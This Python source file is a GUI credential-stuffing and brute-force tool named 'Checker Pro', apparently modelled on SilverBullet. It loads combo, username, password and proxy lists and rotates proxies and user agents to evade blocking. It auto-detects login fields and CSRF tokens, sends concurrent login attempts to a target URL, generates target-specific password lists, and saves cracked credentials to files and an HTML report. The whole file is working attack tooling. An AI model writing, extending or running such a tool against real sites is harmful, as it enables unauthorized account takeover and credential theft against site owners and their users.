import customtkinter as ctk
import asyncio
import aiohttp
import threading
import time
import re
import random
import os
import webbrowser
from datetime import datetime
from tkinter import filedialog, messagebox

# --- KONFIGURACJA UI ---
ctk.set_appearance_mode("Dark")
ctk.set_default_color_theme("dark-blue")

COLOR_BG = "#000000"
COLOR_PANEL = "#0a0a0a"
COLOR_BORDER = "#333333"
COLOR_ACCENT = "#00bcd4"
COLOR_HIT = "#00ff00"
COLOR_FAIL = "#ff3333"
COLOR_WARN = "#ffaa00"
COLOR_DETECT = "#d500f9"
COLOR_GEN = "#ff007f"
COLOR_PROXY = "#9c27b0"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15"
]

COMMON_PASSWORDS = [
    "123456", "123456789", "12345", "password", "admin", "1234", "12345678", "123",
    "pass", "admin123", "123123", "111111", "qwerty", "root", "toor", "admin1",
    "zaq12wsx", "master", "login", "user", "guest", "test"
]

class SilverBulletReplica(ctk.CTk):
    def __init__(self):
        super().__init__()

        self.title("CHECKER PRO [Professional v8.1]")
        self.geometry("1050x850")
        self.configure(fg_color=COLOR_BG)
        
        self.running = False
        self.found_flag = False
        self.combo_list = []
        self.proxy_list = []
        self.user_list = []
        self.password_list = COMMON_PASSWORDS.copy()
        self.stats = {"total": 0, "hits": 0, "fails": 0, "errors": 0, "proxy_errors": 0}
        self.start_time = 0
        self.active_proxies = []

        self.grid_columnconfigure(1, weight=1)
        self.grid_rowconfigure(0, weight=1)

        # --- SIDEBAR ---
        self.sidebar = ctk.CTkFrame(self, width=260, corner_radius=0, fg_color=COLOR_PANEL, border_width=0)
        self.sidebar.grid(row=0, column=0, sticky="nsew")
        
        ctk.CTkLabel(self.sidebar, text="CHECKER\nPRO", font=ctk.CTkFont(size=24, weight="bold"), text_color=COLOR_ACCENT).pack(pady=(15, 10))

        # Target Config
        self.create_sidebar_header("🎯 TARGET CONFIG")
        self.url_entry = self.create_input("Login URL", "http://localhost:8080/login.php")
        
        self.detect_btn = ctk.CTkButton(self.sidebar, text="⚡ AUTO DETECT FIELDS", command=self.run_auto_detect, 
                                       fg_color=COLOR_BG, border_color=COLOR_DETECT, text_color=COLOR_DETECT, 
                                       border_width=1, hover_color="#222", height=25)
        self.detect_btn.pack(pady=(5, 10), padx=15, fill="x")

        self.user_field = self.create_input("Username Field", "username")
        self.pass_field = self.create_input("Password Field", "password")
        self.csrf_field = self.create_input("CSRF Token (Opt)", "user_token") 
        self.success_key = self.create_input("Success Keyword", "index.php") 

        # Data Configuration
        self.create_sidebar_header("📁 DATA CONFIG")
        
        # Load Usernames Button
        self.load_user_btn = ctk.CTkButton(self.sidebar, text="👤 LOAD USERNAME LIST", command=self.load_user_list,
                                          fg_color="#333", hover_color="#555", height=30)
        self.load_user_btn.pack(pady=(5, 5), padx=15, fill="x")
        
        # Load Passwords Button
        self.load_pass_btn = ctk.CTkButton(self.sidebar, text="🔑 LOAD PASSWORD LIST", command=self.load_password_file,
                                          fg_color="#333", hover_color="#555", height=30)
        self.load_pass_btn.pack(pady=(5, 5), padx=15, fill="x")
        
        # Load Combo Button
        self.load_combo_btn = ctk.CTkButton(self.sidebar, text="📂 LOAD COMBO LIST", command=self.load_combo_file,
                                           fg_color="#333", hover_color="#555", height=30)
        self.load_combo_btn.pack(pady=(5, 10), padx=15, fill="x")
        
        self.data_status = ctk.CTkLabel(self.sidebar, text="No data loaded", text_color="gray", font=("Arial", 9))
        self.data_status.pack(pady=(0, 5))
        
        # Quick Generate Test Data
        self.test_data_btn = ctk.CTkButton(self.sidebar, text="⚡ QUICK TEST DATA", command=self.generate_test_data,
                                          fg_color=COLOR_WARN, hover_color="#ff8c00", height=25)
        self.test_data_btn.pack(pady=(5, 15), padx=15, fill="x")

        # Proxy Configuration
        self.create_sidebar_header("🌐 PROXY CONFIG")
        self.load_proxy_btn = ctk.CTkButton(self.sidebar, text="📥 LOAD PROXY LIST", command=self.load_proxy_list,
                                           fg_color=COLOR_PROXY, hover_color="#7b1fa2", height=30)
        self.load_proxy_btn.pack(pady=(5, 5), padx=15, fill="x")
        
        self.test_proxy_btn = ctk.CTkButton(self.sidebar, text="🔍 TEST PROXY CONNECTION", command=self.test_proxy_connection,
                                           fg_color="#444", hover_color="#666", height=25)
        self.test_proxy_btn.pack(pady=(0, 5), padx=15, fill="x")
        
        self.proxy_status = ctk.CTkLabel(self.sidebar, text="No proxy loaded", text_color="gray", font=("Arial", 9))
        self.proxy_status.pack(pady=(0, 10))

        # Performance
        self.create_sidebar_header("⚡ PERFORMANCE")
        self.slider = ctk.CTkSlider(self.sidebar, from_=1, to=100, number_of_steps=99, progress_color=COLOR_ACCENT, height=15)
        self.slider.set(5) 
        self.slider.pack(pady=5, padx=15, fill="x")
        self.thread_lbl = ctk.CTkLabel(self.sidebar, text="Threads: 5 (Medium)", text_color="gray", font=("Arial", 10))
        self.thread_lbl.pack(pady=0)
        self.slider.configure(command=lambda v: self.thread_lbl.configure(text=f"Threads: {int(v)}"))
        
        # Stop on Hit Checkbox
        self.stop_on_hit_var = ctk.BooleanVar(value=True)
        self.stop_check = ctk.CTkCheckBox(self.sidebar, text="Stop on Success", variable=self.stop_on_hit_var, 
                                         text_color="white", font=("Arial", 11), hover_color=COLOR_ACCENT, 
                                         checkmark_color="black", fg_color=COLOR_ACCENT)
        self.stop_check.pack(pady=(10, 0), padx=15, anchor="w")

        # Main Buttons
        self.start_btn = ctk.CTkButton(self.sidebar, text="▶ INITIATE ATTACK", fg_color=COLOR_HIT, text_color="black", 
                                      hover_color="#388e3c", command=self.start_attack, height=40, font=("Arial", 12, "bold"))
        self.start_btn.pack(pady=(20, 5), padx=15, fill="x")
        
        self.stop_btn = ctk.CTkButton(self.sidebar, text="■ ABORT", fg_color=COLOR_FAIL, text_color="white", 
                                     hover_color="#d32f2f", command=self.stop_attack, state="disabled", height=35)
        self.stop_btn.pack(pady=5, padx=15, fill="x")
        
        # Report Button
        self.report_btn = ctk.CTkButton(self.sidebar, text="📄 OPEN REPORT", fg_color="#444", text_color="white", 
                                       hover_color="#666", command=self.open_report, state="disabled")
        self.report_btn.pack(pady=(20, 10), padx=15, fill="x", side="bottom")

        # --- MAIN AREA ---
        self.tabview = ctk.CTkTabview(self, fg_color=COLOR_BG)
        self.tabview.grid(row=0, column=1, sticky="nsew", padx=15, pady=15)
        
        self.tab_attack = self.tabview.add("   ⚔️ ATTACK CONSOLE   ")
        self.tab_gen = self.tabview.add("   🏭 COMBO GENERATOR   ")

        self.setup_attack_tab()
        self.setup_generator_tab()

    def create_sidebar_header(self, text):
        ctk.CTkLabel(self.sidebar, text=text, font=("Arial", 11, "bold"), text_color="#888").pack(pady=(10, 2), padx=15, anchor="w")

    def create_input(self, placeholder, default):
        entry = ctk.CTkEntry(self.sidebar, placeholder_text=placeholder, height=28, fg_color="#222", 
                            border_color="#444", text_color="white", font=("Arial", 10))
        if default: entry.insert(0, default)
        entry.pack(pady=2, padx=15, fill="x")
        return entry

    def setup_attack_tab(self):
        self.tab_attack.grid_columnconfigure(0, weight=1)
        self.tab_attack.grid_rowconfigure(2, weight=1)

        # Stats Frame
        self.stats_frame = ctk.CTkFrame(self.tab_attack, height=80, fg_color="transparent")
        self.stats_frame.grid(row=0, column=0, sticky="ew", pady=(0, 15))
        
        self.stat_total = self.create_stat_card(self.stats_frame, "REQUESTS", "0", 0, "white")
        self.stat_hits = self.create_stat_card(self.stats_frame, "HITS", "0", 1, COLOR_HIT)
        self.stat_cpm = self.create_stat_card(self.stats_frame, "CPM", "0", 2, COLOR_ACCENT)
        self.stat_err = self.create_stat_card(self.stats_frame, "HTTP ERR", "0", 3, COLOR_FAIL)
        self.stat_proxy = self.create_stat_card(self.stats_frame, "PROXY ERR", "0", 4, COLOR_PROXY)

        # Log Box
        ctk.CTkLabel(self.tab_attack, text=" > LIVE TRAFFIC LOG", anchor="w", text_color="gray", 
                    font=("Consolas", 12)).grid(row=1, column=0, sticky="w", pady=(10, 0))
        
        self.log_box = ctk.CTkTextbox(self.tab_attack, font=("Consolas", 11), fg_color="#111", 
                                     text_color="#ccc", border_color="#333", border_width=1)
        self.log_box.grid(row=2, column=0, sticky="nsew", pady=(5, 15))
        self.log_box.configure(state="disabled")

        # Hits Box
        ctk.CTkLabel(self.tab_attack, text=" > VALID CREDENTIALS", anchor="w", text_color=COLOR_HIT, 
                    font=("Consolas", 12, "bold")).grid(row=3, column=0, sticky="w", pady=(10, 0))
        
        self.hits_box = ctk.CTkTextbox(self.tab_attack, height=100, font=("Consolas", 13), fg_color="#111", 
                                      text_color=COLOR_HIT, border_color=COLOR_HIT, border_width=2)
        self.hits_box.grid(row=4, column=0, sticky="ew", pady=(5, 15))
        self.hits_box.configure(state="disabled")
        
        # Status Label z Quick Actions
        status_frame = ctk.CTkFrame(self.tab_attack, fg_color="transparent")
        status_frame.grid(row=5, column=0, sticky="ew", pady=(0, 5))
        status_frame.grid_columnconfigure(0, weight=1)
        
        self.combo_status_lbl = ctk.CTkLabel(status_frame, text="No data loaded. Use Quick Test or load files.", 
                                           text_color=COLOR_WARN, font=("Arial", 10))
        self.combo_status_lbl.grid(row=0, column=0, sticky="w")
        
        # Proxy Status in Attack Tab
        self.proxy_status_lbl = ctk.CTkLabel(status_frame, text="Proxy: Not loaded", text_color="gray", font=("Arial", 10))
        self.proxy_status_lbl.grid(row=1, column=0, sticky="w", pady=(2, 0))
        
        # Quick action buttons
        quick_frame = ctk.CTkFrame(self.tab_attack, fg_color="transparent", height=30)
        quick_frame.grid(row=6, column=0, sticky="ew", pady=(0, 10))
        quick_frame.grid_columnconfigure(0, weight=1)
        quick_frame.grid_columnconfigure(1, weight=1)
        
        quick_test_btn = ctk.CTkButton(quick_frame, text="⚡ Quick Test", command=self.generate_test_data,
                                      fg_color=COLOR_WARN, hover_color="#ff8c00", height=25, width=120)
        quick_test_btn.grid(row=0, column=0, padx=(0, 5))
        
        load_combo_btn = ctk.CTkButton(quick_frame, text="📂 Load Combo", command=self.load_combo_file,
                                      fg_color="#444", hover_color="#666", height=25, width=120)
        load_combo_btn.grid(row=0, column=1, padx=(5, 0))

    def setup_generator_tab(self):
        self.tab_gen.grid_columnconfigure(0, weight=1)
        ctk.CTkLabel(self.tab_gen, text="TARGET SPECIFIC WORDLIST GENERATOR", 
                    font=("Arial", 18, "bold"), text_color=COLOR_GEN).pack(pady=20)
        ctk.CTkLabel(self.tab_gen, text="1. Target Keyword", anchor="w").pack(fill="x", padx=50)
        self.gen_keyword = ctk.CTkEntry(self.tab_gen, placeholder_text="e.g. facebook")
        self.gen_keyword.pack(fill="x", padx=50, pady=(0, 15))
        ctk.CTkLabel(self.tab_gen, text="2. Admin Users", anchor="w").pack(fill="x", padx=50)
        self.gen_users = ctk.CTkEntry(self.tab_gen)
        self.gen_users.insert(0, "admin,root,support,user,test")
        self.gen_users.pack(fill="x", padx=50, pady=(0, 20))
        self.gen_btn = ctk.CTkButton(self.tab_gen, text="⚙️ GENERATE & LOAD COMBO", 
                                    fg_color=COLOR_GEN, hover_color="#b00058", height=40, command=self.generate_combo)
        self.gen_btn.pack(fill="x", padx=50)
        self.gen_log = ctk.CTkTextbox(self.tab_gen, height=200, fg_color="#111", text_color="#ccc")
        self.gen_log.pack(fill="both", expand=True, padx=20, pady=20)
        self.gen_log.insert("0.0", "Ready to generate list...\n")

    def create_stat_card(self, parent, title, value, col, color):
        frame = ctk.CTkFrame(parent, fg_color="#111", border_color="#333", border_width=1, corner_radius=5)
        frame.grid(row=0, column=col, sticky="ew", padx=5)
        parent.grid_columnconfigure(col, weight=1)
        ctk.CTkLabel(frame, text=title, font=("Arial", 9, "bold"), text_color="#666").pack(pady=(8,0))
        lbl = ctk.CTkLabel(frame, text=value, font=("Arial", 22, "bold"), text_color=color)
        lbl.pack(pady=(0,8))
        return lbl

    # ==================== PROXY FUNCTIONS ====================

    def load_proxy_list(self):
        file_path = filedialog.askopenfilename(title="Select Proxy File", 
                                              filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
        if file_path:
            try:
                self.proxy_list = []
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        proxy = line.strip()
                        if proxy and ':' in proxy:
                            self.proxy_list.append(proxy)
                
                self.proxy_status.configure(text=f"Proxies: {len(self.proxy_list)} loaded", text_color=COLOR_PROXY)
                self.proxy_status_lbl.configure(text=f"Proxy: {len(self.proxy_list)} loaded", text_color=COLOR_PROXY)
                self.log_sys(f"✅ Proxy list loaded: {len(self.proxy_list)} proxies from {os.path.basename(file_path)}")
                messagebox.showinfo("Success", f"Loaded {len(self.proxy_list)} proxies!")
                
                # Store active proxies for rotation
                self.active_proxies = self.proxy_list.copy()
                
            except Exception as e:
                self.log_sys(f"❌ Error loading proxy file: {str(e)}")
                messagebox.showerror("Error", f"Failed to load proxy file:\n{str(e)}")

    def test_proxy_connection(self):
        if not self.proxy_list:
            self.log_sys("❌ No proxy loaded! Load proxy list first.")
            return
        
        self.log_sys("🔍 Testing proxy connection...")
        self.test_proxy_btn.configure(state="disabled", text="TESTING...")
        
        # Test first 3 proxies
        test_proxies = self.proxy_list[:3] if len(self.proxy_list) >= 3 else self.proxy_list
        threading.Thread(target=lambda: asyncio.run(self.async_test_proxies(test_proxies)), daemon=True).start()

    async def async_test_proxies(self, test_proxies):
        results = []
        for proxy in test_proxies:
            try:
                proxy_url = f"http://{proxy}"
                timeout = aiohttp.ClientTimeout(total=10)
                
                async with aiohttp.ClientSession(timeout=timeout) as session:
                    async with session.get("http://httpbin.org/ip", proxy=proxy_url, timeout=8) as response:
                        if response.status == 200:
                            data = await response.json()
                            ip = data.get('origin', 'Unknown')
                            results.append(f"✅ {proxy} - Working (IP: {ip})")
                        else:
                            results.append(f"❌ {proxy} - Failed (HTTP {response.status})")
            except Exception as e:
                results.append(f"❌ {proxy} - Error: {str(e)[:50]}")
        
        self.log_sys("📊 Proxy Test Results:")
        for result in results:
            self.log_sys(f"  {result}")
        
        working = sum(1 for r in results if "✅" in r)
        self.log_sys(f"📈 Working: {working}/{len(results)} proxies")
        
        self.test_proxy_btn.configure(state="normal", text="🔍 TEST PROXY CONNECTION")

    def get_random_proxy(self):
        """Get random proxy from active list, remove dead ones"""
        if not self.active_proxies:
            # Refresh active proxies if all are dead
            self.active_proxies = self.proxy_list.copy()
        
        if self.active_proxies:
            proxy = random.choice(self.active_proxies)
            return f"http://{proxy}"
        return None

    def mark_proxy_dead(self, proxy_url):
        """Mark a proxy as dead (remove from active list)"""
        if proxy_url and proxy_url.startswith("http://"):
            proxy = proxy_url.replace("http://", "")
            if proxy in self.active_proxies:
                self.active_proxies.remove(proxy)
                self.log_raw(f"[PROXY DEAD] Removed: {proxy}")

    # ==================== FILE LOADING FUNCTIONS ====================
    
    def load_combo_file(self):
        file_path = filedialog.askopenfilename(title="Select Combo File", 
                                              filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
        if file_path:
            try:
                self.combo_list = []
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        line = line.strip()
                        if line and ':' in line:
                            parts = line.split(':', 1)
                            if len(parts) == 2:
                                self.combo_list.append((parts[0].strip(), parts[1].strip()))
                
                self.data_status.configure(text=f"Loaded: {len(self.combo_list)} combos", text_color=COLOR_HIT)
                self.combo_status_lbl.configure(text=f"Loaded: {len(self.combo_list)} combos from {os.path.basename(file_path)}", 
                                               text_color=COLOR_HIT)
                self.log_sys(f"✅ Combo file loaded: {len(self.combo_list)} credentials")
            except Exception as e:
                self.log_sys(f"❌ Error loading combo file: {str(e)}")
                messagebox.showerror("Error", f"Failed to load combo file:\n{str(e)}")

    def load_password_file(self):
        file_path = filedialog.askopenfilename(title="Select Password File", 
                                              filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
        if file_path:
            try:
                self.password_list = []
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        pwd = line.strip()
                        if pwd:
                            self.password_list.append(pwd)
                
                self.data_status.configure(text=f"Passwords: {len(self.password_list)}", text_color=COLOR_HIT)
                self.log_sys(f"✅ Password list loaded: {len(self.password_list)} passwords")
                messagebox.showinfo("Success", f"Loaded {len(self.password_list)} passwords!")
            except Exception as e:
                self.log_sys(f"❌ Error loading password file: {str(e)}")
                messagebox.showerror("Error", f"Failed to load password file:\n{str(e)}")

    def load_user_list(self):
        file_path = filedialog.askopenfilename(title="Select Username File", 
                                              filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
        if file_path:
            try:
                self.user_list = []
                with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                    for line in f:
                        user = line.strip()
                        if user:
                            self.user_list.append(user)
                
                self.data_status.configure(text=f"Users: {len(self.user_list)}", text_color=COLOR_HIT)
                self.log_sys(f"✅ User list loaded: {len(self.user_list)} usernames")
                messagebox.showinfo("Success", f"Loaded {len(self.user_list)} usernames!")
            except Exception as e:
                self.log_sys(f"❌ Error loading user file: {str(e)}")
                messagebox.showerror("Error", f"Failed to load user file:\n{str(e)}")

    def generate_test_data(self):
        """Generate quick test data for immediate testing"""
        # Create test usernames
        test_usernames = [
            "admin", "administrator", "root", "user", "test", "guest",
            "admin123", "user123", "test123", "demo", "demo123",
            "john", "jane", "smith", "alex", "michael", "sarah"
        ]
        
        # Create test passwords (common + variations)
        test_passwords = COMMON_PASSWORDS + ["admin123", "user123", "test123", "demo123"]
        
        # Create combos: username:password
        self.combo_list = []
        for user in test_usernames:
            for pwd in test_passwords[:10]:  # Use first 10 passwords to keep it manageable
                self.combo_list.append((user, pwd))
        
        # Also add some specific combos
        specific_combos = [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "123456"),
            ("root", "root"),
            ("root", "toor"),
            ("user", "user"),
            ("test", "test"),
            ("guest", "guest")
        ]
        
        for user, pwd in specific_combos:
            if (user, pwd) not in self.combo_list:
                self.combo_list.append((user, pwd))
        
        self.data_status.configure(text=f"Test: {len(self.combo_list)} combos", text_color=COLOR_WARN)
        self.combo_status_lbl.configure(text=f"Loaded: {len(self.combo_list)} test combos (Quick Test)", text_color=COLOR_WARN)
        self.log_sys(f"✅ Generated test data: {len(self.combo_list)} combos")
        messagebox.showinfo("Test Data Generated", 
                          f"Created {len(self.combo_list)} test combinations.\n\n"
                          f"Usernames: {len(test_usernames)}\n"
                          f"Passwords: {len(test_passwords)}\n\n"
                          f"Ready for testing!")

    def generate_combo(self):
        keyword = self.gen_keyword.get().strip()
        users = [u.strip() for u in self.gen_users.get().split(",")]
        if not keyword:
            self.gen_log.insert("end", "ERROR: Keyword required!\n"); return
        self.gen_log.delete("0.0", "end")
        self.gen_log.insert("end", f"Generating list for target: {keyword}\n")
        passwords = []
        passwords.extend(COMMON_PASSWORDS)
        passwords.append(keyword)
        passwords.append(f"{keyword}123")
        passwords.append(f"{keyword}2024")
        passwords.append(f"{keyword}2025")
        passwords.append(f"{keyword}!")
        passwords.append(f"admin@{keyword}")
        combo = []
        for u in users:
            for p in passwords:
                combo.append(f"{u}:{p}")
                if u != p: combo.append(f"{u}:{u}")
        filename = f"combo_{keyword}.txt"
        with open(filename, "w") as f: f.write("\n".join(combo))
        self.gen_log.insert("end", f"Done! Generated {len(combo)} credentials.\nFile saved: {filename}\n")
        self.combo_list = []
        for line in combo:
            if ":" in line: u, p = line.split(":", 1); self.combo_list.append((u, p))
        self.data_status.configure(text=f"Loaded: {len(self.combo_list)} combos", text_color=COLOR_GEN)
        self.combo_status_lbl.configure(text=f"Loaded: {len(self.combo_list)} lines ({filename})", text_color=COLOR_GEN)
        self.log_sys(f"Auto-loaded generated combo: {len(self.combo_list)} lines.")
        self.tabview.set("   ⚔️ ATTACK CONSOLE   ")

    def log_sys(self, msg): 
        self.log_raw(f"[SYSTEM] {msg}")
    
    def log_raw(self, msg):
        ts = datetime.now().strftime("%H:%M:%S")
        self.log_box.configure(state="normal")
        self.log_box.insert("end", f"{ts} > {msg}\n")
        self.log_box.see("end")
        self.log_box.configure(state="disabled")

    def update_stats(self):
        if self.running:
            elapsed = time.time() - self.start_time
            cpm = int((self.stats["total"] / elapsed) * 60) if elapsed > 0 else 0
            self.stat_total.configure(text=str(self.stats["total"]))
            self.stat_hits.configure(text=str(self.stats["hits"]))
            self.stat_cpm.configure(text=str(cpm))
            self.stat_err.configure(text=str(self.stats["errors"]))
            self.stat_proxy.configure(text=str(self.stats["proxy_errors"]))
            self.after(500, self.update_stats)

    def run_auto_detect(self):
        url = self.url_entry.get()
        if not url.startswith("http"): self.log_sys("Error: Invalid URL"); return
        self.detect_btn.configure(state="disabled", text="SCANNING...")
        threading.Thread(target=lambda: asyncio.run(self.async_detect(url))).start()

    async def async_detect(self, url):
        self.log_sys(f"Scanning: {url}...")
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(url, timeout=10, headers={"User-Agent": "Mozilla/5.0"}) as r:
                    html = await r.text()
                    pass_name = ""
                    m_pass = re.search(r'<input[^>]*type=["\']password["\'][^>]*name=["\']([^"\']+)["\']', html, re.IGNORECASE)
                    if m_pass: pass_name = m_pass.group(1)
                    user_name = ""
                    inputs = re.findall(r'<input[^>]*name=["\']([^"\']+)["\']', html, re.IGNORECASE)
                    for inp in inputs:
                        if inp != pass_name and "token" not in inp and "csrf" not in inp: user_name = inp; break
                    token_name = ""
                    m_token = re.search(r'<input[^>]*type=["\']hidden["\'][^>]*name=["\']([^"\']*(?:token|csrf|nonce)[^"\']*)["\']', html, re.IGNORECASE)
                    if m_token: token_name = m_token.group(1)
                    self.log_sys(f"Scan complete!")
                    if pass_name: self.pass_field.delete(0, "end"); self.pass_field.insert(0, pass_name); self.log_sys(f"-> PASS: {pass_name}")
                    if user_name: self.user_field.delete(0, "end"); self.user_field.insert(0, user_name); self.log_sys(f"-> USER: {user_name}")
                    if token_name: self.csrf_field.delete(0, "end"); self.csrf_field.insert(0, token_name); self.log_sys(f"-> TOKEN: {token_name}")
                    else: self.csrf_field.delete(0, "end"); self.log_sys("-> No Token")
        except Exception as e: self.log_sys(f"Scan failed: {str(e)}")
        self.detect_btn.configure(state="normal", text="⚡ AUTO DETECT FIELDS")

    def start_attack(self):
        # Check what data we have
        if not self.combo_list and not self.user_list:
            self.log_sys("❌ ERROR: No data loaded! Please:")
            self.log_sys("   1. Load a combo list (user:pass format)")
            self.log_sys("   2. Load username list + password list")
            self.log_sys("   3. Use QUICK TEST DATA button")
            return
        
        # If we have user list but no combo list, and password list exists
        if self.user_list and not self.combo_list and self.password_list:
            self.log_sys(f"Generating combos from {len(self.user_list)} users and {len(self.password_list)} passwords...")
            self.combo_list = []
            for user in self.user_list:
                for pwd in self.password_list[:50]:  # Limit to first 50 passwords
                    self.combo_list.append((user, pwd))
            self.log_sys(f"Created {len(self.combo_list)} combos for testing")
        
        if not self.combo_list:
            self.log_sys("❌ ERROR: No combos to test! Please load data first.")
            return
        
        self.running = True
        self.found_flag = False
        self.start_btn.configure(state="disabled", text="⚡ ATTACKING...")
        self.stop_btn.configure(state="normal")
        self.report_btn.configure(state="disabled")
        
        self.stats = {"total": 0, "hits": 0, "fails": 0, "errors": 0, "proxy_errors": 0}
        self.start_time = time.time()
        
        cfg = {
            "url": self.url_entry.get(),
            "user_f": self.user_field.get(),
            "pass_f": self.pass_field.get(),
            "csrf_f": self.csrf_field.get(),
            "key": self.success_key.get(),
            "use_proxy": len(self.proxy_list) > 0
        }
        
        self.log_sys(f"🚀 Engine Started. Target: {cfg['url']}")
        self.log_sys(f"📊 Total Combos: {len(self.combo_list)} | Threads: {int(self.slider.get())}")
        if cfg['use_proxy']:
            self.log_sys(f"🌐 Using {len(self.proxy_list)} proxies")
        else:
            self.log_sys("⚠️  Running without proxy (direct connection)")
        
        self.update_stats()
        threading.Thread(target=lambda: asyncio.run(self.async_engine(cfg)), daemon=True).start()

    def stop_attack(self):
        self.running = False
        self.log_sys("🛑 Aborting attack...")
        self.start_btn.configure(state="normal", text="▶ INITIATE ATTACK")
        self.stop_btn.configure(state="disabled")

    async def async_engine(self, cfg):
        sem = asyncio.Semaphore(int(self.slider.get()))
        async with aiohttp.ClientSession() as session:
            tasks = []
            for user, pwd in self.combo_list:
                if not self.running or self.found_flag: break
                await asyncio.sleep(0.5) 
                tasks.append(asyncio.create_task(self.check(sem, session, cfg, user, pwd)))
            await asyncio.gather(*tasks)
            self.running = False
            self.log_sys("✅ Queue finished.")
            self.start_btn.configure(state="normal", text="▶ INITIATE ATTACK")
            self.stop_btn.configure(state="disabled")

    async def check(self, sem, session, cfg, user, pwd):
        async with sem:
            if self.found_flag: return
            
            ua = random.choice(USER_AGENTS)
            proxy_url = None
            
            if cfg['use_proxy'] and self.proxy_list:
                proxy_url = self.get_random_proxy()
            
            try:
                csrf_token = None
                headers = {"User-Agent": ua}
                
                try:
                    # GET request to fetch CSRF token
                    async with session.get(cfg['url'], headers=headers, proxy=proxy_url, timeout=10) as r:
                        if r.status == 200:
                            html = await r.text()
                            if cfg['csrf_f']:
                                patterns = [f"name=['\"]{cfg['csrf_f']}['\"].*?value=['\"]([^'\"]+)['\"]", 
                                          f"value=['\"]([^'\"]+)['\"].*?name=['\"]{cfg['csrf_f']}['\"]", 
                                          r"value=['\"]([a-f0-9]{{32}})['\"]"]
                                for pat in patterns:
                                    m = re.search(pat, html, re.IGNORECASE | re.DOTALL)
                                    if m: 
                                        csrf_token = m.group(1)
                                        break
                except aiohttp.ClientProxyConnectionError:
                    self.stats["proxy_errors"] += 1
                    self.mark_proxy_dead(proxy_url)
                    self.log_raw(f"[PROXY DEAD] {user}")
                    return
                except Exception as e:
                    self.stats["errors"] += 1
                    return

                # Prepare POST data
                data = {cfg['user_f']: user, cfg['pass_f']: pwd, "Login": "Login"}
                if csrf_token and cfg['csrf_f']:
                    data[cfg['csrf_f']] = csrf_token
                
                headers["Referer"] = cfg['url']
                headers["Content-Type"] = "application/x-www-form-urlencoded"

                # Send login request
                try:
                    async with session.post(cfg['url'], data=data, headers=headers, 
                                          proxy=proxy_url, timeout=10) as r:
                        
                        text = await r.text()
                        final_url = str(r.url)
                        self.stats["total"] += 1
                        
                        # Check for success
                        success = False
                        if "index.php" in final_url: 
                            success = True
                        if cfg['key'] and cfg['key'] in text: 
                            success = True
                        
                        if success:
                            self.stats["hits"] += 1
                            self.log_raw(f"[HIT] {user}:{pwd} (Success)")
                            self.hits_box.configure(state="normal")
                            self.hits_box.insert("end", f"{user}:{pwd}\n")
                            self.hits_box.configure(state="disabled")
                            print('\a')  # System beep
                            
                            with open("hits.txt", "a") as f:
                                f.write(f"{user}:{pwd}\n")
                            
                            # Generate report and stop if configured
                            self.generate_report(user, pwd)
                            if self.stop_on_hit_var.get():
                                self.found_flag = True
                                self.log_sys("🎯 TARGET COMPROMISED. STOPPING ATTACK...")
                        else:
                            self.stats["fails"] += 1
                            self.log_raw(f"[FAIL] HTTP {r.status} | {user}")
                            
                except aiohttp.ClientProxyConnectionError:
                    self.stats["proxy_errors"] += 1
                    self.mark_proxy_dead(proxy_url)
                    self.log_raw(f"[PROXY ERR] {user}")
                except Exception as e:
                    self.stats["errors"] += 1
                    self.log_raw(f"[ERROR] {user} - {str(e)[:50]}")
                    
            except Exception as e:
                self.stats["errors"] += 1

    def generate_report(self, user, pwd):
        html_content = f"""
        <html>
        <body style="background-color: #111; color: #fff; font-family: monospace; padding: 40px;">
            <div style="border: 2px solid #00ff00; padding: 20px; max-width: 600px; margin: 0 auto;">
                <h1 style="color: #00ff00; text-align: center;">[ CHECKER PRO - PENETRATION REPORT ]</h1>
                <hr style="border-color: #333;">
                <p><strong>DATE:</strong> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
                <p><strong>TARGET:</strong> {self.url_entry.get()}</p>
                <p><strong>STATUS:</strong> <span style="color: #00ff00; font-weight: bold;">VULNERABLE (SUCCESS)</span></p>
                <hr style="border-color: #333;">
                <h2>COMPROMISED CREDENTIALS:</h2>
                <div style="background-color: #222; padding: 15px; border-left: 5px solid #00ff00; font-size: 1.5em;">
                    USER: <span style="color: #00bcd4;">{user}</span><br>
                    PASS: <span style="color: #ff007f;">{pwd}</span>
                </div>
                <hr style="border-color: #333;">
                <p><strong>PROXY USED:</strong> {len(self.proxy_list) if self.proxy_list else 'No'}</p>
                <p style="text-align: center; color: #666;">Generated by Checker Pro v8.1</p>
            </div>
        </body>
        </html>
        """
        with open("report.html", "w") as f:
            f.write(html_content)
        
        self.report_btn.configure(state="normal", fg_color="#00ff00", text_color="black", text="📄 OPEN REPORT")
        self.log_sys("📄 REPORT GENERATED: report.html")

    def open_report(self):
        webbrowser.open("report.html")

if __name__ == "__main__":
    app = SilverBulletReplica()
    app.mainloop()
